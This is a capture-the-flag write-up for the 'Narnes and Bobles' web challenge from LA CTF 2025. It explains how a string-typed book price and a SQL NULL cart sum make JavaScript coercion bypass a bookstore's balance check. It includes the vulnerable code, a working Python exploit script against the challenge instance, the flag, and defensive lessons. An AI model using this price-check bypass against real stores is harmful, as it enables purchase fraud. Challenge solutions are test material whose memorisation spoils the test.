# Narnes and Bobles - LA CTF 2025 Writeup

**Category:** Web
**Points:** 144
**Solves:** 143

> I heard Amazon killed a certain book store so I'm gonna make my own book store and kill Amazon.

## TL;DR

JavaScript type coercion is weird. A string price `"10"` combined with SQL returning `NULL` for an empty cart creates a bypass where `"0101000000" + null` becomes `"0101000000null"`, which can't be compared to a number properly, so the price check always passes.

## The Setup

We've got an online bookstore where you can buy books (or samples). You start with $1,000 balance and there's a flag book that costs... $1,000,000. Classic "buy the thing you can't afford" challenge.

The interesting books:
- Part-Time Parliament - $10 (but wait, there's a twist!)
- End of Cryptography - $20
- AVDestroyer Origin Lore - $40
- **Flag** - $1,000,000 💀

## Digging Into the Code

Looking at `books.json`, something caught my eye:

```json
{
  "id": "a3e33c2505a19d18",
  "title": "The Part-Time Parliament",
  "file": "part-time-parliament.pdf",
  "price": "10"  // <-- This is a STRING, not a number!
},
{
  "id": "2a16e349fb9045fa",
  "title": "Flag",
  "file": "flag.txt",
  "price": 1000000  // This is a number
}
```

One price is a string `"10"`, the others are numbers. In JavaScript, this is a recipe for chaos.

## The Vulnerability

When you add items to your cart, the server checks if you can afford them:

```javascript
// Calculate how much the new items cost
const additionalSum = productsToAdd
  .filter((product) => !+product.is_sample)
  .map((product) => booksLookup.get(product.book_id).price ?? 99999999)
  .reduce((l, r) => l + r, 0);

// Get existing cart total from database
const [{ cartSum }] = await db`SELECT SUM(books.price) AS cartSum ...`;

// The check
if (additionalSum + cartSum > balance) {
  return res.json({ err: 'too poor, have you considered geting more money?' });
}
```

Here's where it gets spicy. Let's trace through what happens when we add Part-Time Parliament AND the Flag in one request:

### The `additionalSum` Calculation

```javascript
// prices array: ["10", 1000000]
// reduce with initial value 0:

0 + "10"        = "010"           // JavaScript concatenates! 😱
"010" + 1000000 = "0101000000"    // Still concatenating!

// additionalSum = "0101000000" (a STRING!)
```

### The `cartSum` Problem

When your cart is empty, the SQL query `SELECT SUM(books.price)` returns `NULL` (not 0!).

### The Magic Moment

```javascript
if (additionalSum + cartSum > balance)
// becomes:
if ("0101000000" + null > 1000)
```

In JavaScript:
```javascript
"0101000000" + null  = "0101000000null"  // String concatenation!
"0101000000null" > 1000  // Compare string to number...
// JavaScript tries to convert "0101000000null" to a number
Number("0101000000null")  = NaN
NaN > 1000  = false  // NaN comparisons are ALWAYS false!
```

**The check passes!** We just added a $1,000,000 book to our cart with only $1,000 balance.

## The Exploit

The key requirements:
1. Start with an **empty cart** (so `cartSum` is `NULL`)
2. Add Part-Time Parliament **first** (so the string price makes `additionalSum` a string)
3. Add the Flag in the **same request** (so the check uses the corrupted `additionalSum`)
4. Both items must be non-samples (`is_sample: false`) to get the full files

```python
import requests
import zipfile
import io

s = requests.Session()
url = "https://narnes-and-bobles-xxx.instancer.lac.tf"

# Register
s.post(f"{url}/register", data={"username": "hacker", "password": "pass"})

# The magic payload - order matters!
payload = {
    "products": [
        {"book_id": "a3e33c2505a19d18", "is_sample": False},  # Part-Time Parliament FIRST
        {"book_id": "2a16e349fb9045fa", "is_sample": False}   # Flag second
    ]
}
s.post(f"{url}/cart/add", json=payload)

# Checkout and grab the flag
r = s.post(f"{url}/cart/checkout")
z = zipfile.ZipFile(io.BytesIO(r.content))
print(z.read("flag.txt").decode())
```

## Flag

```
lactf{matcha_dubai_chocolate_labubu}
```

## Lessons Learned

1. **Type consistency matters** - One string price in a sea of numbers created this whole mess
2. **NULL is not 0** - SQL's NULL behaves differently than you might expect
3. **JavaScript type coercion is chaos** - `"string" + null` = `"stringnull"`, and `NaN > anything` is always `false`
4. **Test your edge cases** - Empty carts, mixed types, boundary conditions

This is why TypeScript exists, folks. 🙃
